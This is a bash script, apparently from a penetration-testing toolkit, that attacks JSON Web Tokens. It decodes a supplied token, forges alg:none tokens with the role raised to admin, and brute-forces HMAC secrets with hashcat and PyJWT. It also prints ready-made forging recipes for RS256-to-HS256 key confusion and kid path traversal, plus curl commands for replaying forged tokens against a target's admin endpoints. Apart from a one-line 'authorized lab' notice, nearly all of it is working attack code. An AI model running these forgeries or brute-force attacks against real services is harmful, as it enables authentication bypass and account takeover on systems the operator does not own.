#!/usr/bin/env bash

# ============================================================
# CPENT Toolkit - JWT Attack Helper
#
# Usage:
#   ./jwt_helper.sh <JWT_TOKEN> [mode]
#
# Modes:
#   decode    Decode & display JWT header/payload (default)
#   none      Test alg:none attack
#   crack     Attempt HMAC secret bruteforce with wordlist
#   forge     Interactive token forge guide
#   all       Run all attacks
#
# Example:
#   ./jwt_helper.sh "eyJhbGciO..." decode
#   ./jwt_helper.sh "eyJhbGciO..." none
#   ./jwt_helper.sh "eyJhbGciO..." crack /usr/share/wordlists/rockyou.txt
#
# Authorized lab/assessment environments only.
# ============================================================

set -u

JWT="${1:-}"
MODE="${2:-decode}"
WORDLIST="${3:-/usr/share/wordlists/rockyou.txt}"

CYAN='\033[0;36m'; GREEN='\033[0;32m'; YELLOW='\033[1;33m'
RED='\033[0;31m'; BLUE='\033[0;34m'; NC='\033[0m'

ok()   { echo -e "${GREEN}[+]${NC} $1"; }
warn() { echo -e "${YELLOW}[!]${NC} $1"; }
info() { echo -e "${BLUE}[*]${NC} $1"; }
hit()  { echo -e "${RED}[!!!]${NC} $1"; }
label(){ echo -e "\n${CYAN}━━━ $1 ━━━${NC}"; }

echo -e "${CYAN}"
echo "============================================================"
echo "               JWT ATTACK HELPER"
echo "============================================================"
echo -e "${NC}"

if [[ -z "$JWT" ]]; then
    echo "Usage: $0 <JWT_TOKEN> [decode|none|crack|forge|all] [wordlist]"
    echo "  Example: $0 'eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9...' none"
    exit 1
fi

# ─────────────────────────────────────────────
# Decode JWT Parts
# ─────────────────────────────────────────────
decode_jwt() {
    label "JWT DECODE"

    # Split JWT into 3 parts
    IFS='.' read -r HEADER PAYLOAD SIGNATURE <<< "$JWT"

    # Base64 padding fix
    pad() {
        local s="$1"
        local pad=$((4 - ${#s} % 4))
        [[ $pad -ne 4 ]] && s="${s}$(printf '=%.0s' $(seq 1 $pad))"
        echo "$s"
    }

    echo -e "${GREEN}[HEADER]:${NC}"
    pad "$HEADER" | base64 -d 2>/dev/null | python3 -m json.tool 2>/dev/null || \
        pad "$HEADER" | base64 -d 2>/dev/null || echo "$HEADER"

    echo
    echo -e "${GREEN}[PAYLOAD]:${NC}"
    pad "$PAYLOAD" | base64 -d 2>/dev/null | python3 -m json.tool 2>/dev/null || \
        pad "$PAYLOAD" | base64 -d 2>/dev/null || echo "$PAYLOAD"

    echo
    echo -e "${GREEN}[SIGNATURE]:${NC} $SIGNATURE"
    echo

    # Extract algorithm
    ALGO=$(pad "$HEADER" | base64 -d 2>/dev/null | python3 -c "import sys,json; d=json.load(sys.stdin); print(d.get('alg','unknown'))" 2>/dev/null || echo "unknown")
    ok "Algorithm detected: $ALGO"

    # Extract common claims
    echo
    info "Key claims:"
    pad "$PAYLOAD" | base64 -d 2>/dev/null | python3 -c "
import sys, json
try:
    d = json.load(sys.stdin)
    for k in ['sub','user','username','role','admin','id','email','exp','iat','iss']:
        if k in d:
            print(f'  {k}: {d[k]}')
except:
    pass
" 2>/dev/null
}

# ─────────────────────────────────────────────
# Algorithm None Attack
# ─────────────────────────────────────────────
attack_none() {
    label "ALG:NONE ATTACK"

    IFS='.' read -r HEADER PAYLOAD SIGNATURE <<< "$JWT"

    pad() {
        local s="$1"
        local pad=$((4 - ${#s} % 4))
        [[ $pad -ne 4 ]] && s="${s}$(printf '=%.0s' $(seq 1 $pad))"
        echo "$s"
    }

    info "Crafting tokens with alg:none (various case variants)..."

    for ALG_NONE in "none" "None" "NONE" "nOnE"; do
        # Build new header with none algorithm
        NEW_HEADER_JSON="{\"alg\":\"${ALG_NONE}\",\"typ\":\"JWT\"}"
        NEW_HEADER_B64=$(echo -n "$NEW_HEADER_JSON" | base64 | tr -d '=' | tr '+/' '-_')

        # Get original payload (decoded, re-encode)
        ORIG_PAYLOAD_JSON=$(pad "$PAYLOAD" | base64 -d 2>/dev/null)

        # Optionally modify payload to be admin (show example)
        ADMIN_PAYLOAD_JSON=$(echo "$ORIG_PAYLOAD_JSON" | python3 -c "
import sys, json
try:
    d = json.load(sys.stdin)
    # Try to elevate role
    for k in ['role','admin','is_admin','user_role','group']:
        if k in d:
            d[k] = 'admin' if isinstance(d[k], str) else True
    print(json.dumps(d))
except:
    print(sys.stdin.read())
" 2>/dev/null || echo "$ORIG_PAYLOAD_JSON")

        ORIG_PAYLOAD_B64=$(echo -n "$ORIG_PAYLOAD_JSON" | base64 | tr -d '=' | tr '+/' '-_')
        ADM_PAYLOAD_B64=$(echo -n "$ADMIN_PAYLOAD_JSON" | base64 | tr -d '=' | tr '+/' '-_')

        NONE_TOKEN_ORIG="${NEW_HEADER_B64}.${ORIG_PAYLOAD_B64}."
        NONE_TOKEN_ADMIN="${NEW_HEADER_B64}.${ADM_PAYLOAD_B64}."

        echo -e "\n${GREEN}[alg: $ALG_NONE] Original payload:${NC}"
        echo "  $NONE_TOKEN_ORIG"
        echo -e "${GREEN}[alg: $ALG_NONE] Admin role escalated:${NC}"
        echo "  $NONE_TOKEN_ADMIN"
    done

    echo
    warn "Test each token by setting it as your JWT cookie/header:"
    echo "  curl -H 'Authorization: Bearer <TOKEN>' http://<TARGET>/api/admin"
    echo "  curl -b 'token=<TOKEN>' http://<TARGET>/dashboard"
}

# ─────────────────────────────────────────────
# HMAC Secret Brute Force
# ─────────────────────────────────────────────
attack_crack() {
    label "HMAC SECRET BRUTEFORCE"

    if ! command -v hashcat >/dev/null 2>&1 && ! python3 -c "import jwt" >/dev/null 2>&1; then
        warn "hashcat or PyJWT not installed. Install with:"
        echo "  sudo apt install hashcat"
        echo "  pip3 install PyJWT"
        echo
        echo "Manual hashcat command:"
        echo "  hashcat -a 0 -m 16500 '$JWT' /usr/share/wordlists/rockyou.txt"
        return
    fi

    if command -v hashcat >/dev/null 2>&1; then
        info "Running hashcat against JWT (mode 16500 = JWT HS256/384/512)..."
        echo "  hashcat -a 0 -m 16500 '$JWT' '$WORDLIST' --show"
        hashcat -a 0 -m 16500 "$JWT" "$WORDLIST" --show 2>/dev/null || true
    fi

    if python3 -c "import jwt" >/dev/null 2>&1; then
        info "Running Python PyJWT bruteforce..."
        python3 - "$JWT" "$WORDLIST" << 'PYEOF'
import sys, jwt

token = sys.argv[1]
wordlist = sys.argv[2]

found = False
try:
    with open(wordlist, 'r', errors='ignore') as f:
        for i, line in enumerate(f):
            secret = line.strip()
            try:
                decoded = jwt.decode(token, secret, algorithms=["HS256","HS384","HS512"])
                print(f"\n[!!!] SECRET FOUND: {secret}")
                print(f"[+]  Decoded payload: {decoded}")
                found = True
                break
            except Exception:
                pass
            if i % 10000 == 0:
                print(f"\r[*] Tried {i} keys...", end='', flush=True)
except FileNotFoundError:
    print(f"[-] Wordlist not found: {wordlist}")

if not found:
    print("\n[-] Secret not found in wordlist.")
PYEOF
    fi
}

# ─────────────────────────────────────────────
# Forge Token Guide
# ─────────────────────────────────────────────
show_forge() {
    label "JWT FORGE GUIDE"

    echo -e "${GREEN}[Method 1] Forge with known secret (Python):${NC}"
    echo '  python3 -c "import jwt; token=jwt.encode({'"'"'sub'"'"':'"'"'admin'"'"','"'"'role'"'"':'"'"'admin'"'"'}, '"'"'secret'"'"', algorithm='"'"'HS256'"'"'); print(token)"'
    echo
    echo -e "${GREEN}[Method 2] RS256 → HS256 Confusion Attack:${NC}"
    echo "  # If server uses RS256, trick it to verify HMAC with public key as secret"
    echo "  # 1. Get the RSA public key from /jwks.json or /.well-known/jwks.json"
    echo "  curl http://<TARGET>/.well-known/jwks.json"
    echo "  # 2. Convert to PEM:"
    echo "  python3 -c \"from jwcrypto import jwk; import json; k=jwk.JWK(**json.load(open('jwk.json'))); print(k.export_to_pem())\""
    echo "  # 3. Sign with public key using HS256:"
    echo "  python3 -c \"import jwt; token=jwt.encode({'role':'admin'}, open('pubkey.pem').read(), algorithm='HS256'); print(token)\""
    echo
    echo -e "${GREEN}[Method 3] jwt_tool (comprehensive):${NC}"
    echo "  git clone https://github.com/ticarpi/jwt_tool && cd jwt_tool"
    echo "  python3 jwt_tool.py <TOKEN> -T          # Interactive tamper"
    echo "  python3 jwt_tool.py <TOKEN> -X a        # alg:none"
    echo "  python3 jwt_tool.py <TOKEN> -X s        # RS256 confusion"
    echo "  python3 jwt_tool.py <TOKEN> -C -d /usr/share/wordlists/rockyou.txt  # crack"
    echo
    echo -e "${GREEN}[Method 4] Kid injection (SQL/Path traversal in kid header):${NC}"
    echo '  # Build header with: {"alg":"HS256","kid":"../../dev/null"}'
    echo '  # Sign with empty string as secret'
    echo "  python3 -c \"import jwt; token=jwt.encode({'role':'admin'}, '', algorithm='HS256', headers={'kid':'../../dev/null'}); print(token)\""
}

# ─────────────────────────────────────────────
# Dispatch
# ─────────────────────────────────────────────
case "$MODE" in
    decode) decode_jwt ;;
    none)   decode_jwt; attack_none ;;
    crack)  decode_jwt; attack_crack ;;
    forge)  decode_jwt; show_forge ;;
    all)    decode_jwt; attack_none; attack_crack; show_forge ;;
    *)      echo "Unknown mode: $MODE"; exit 1 ;;
esac

echo
ok "JWT attack helper complete."
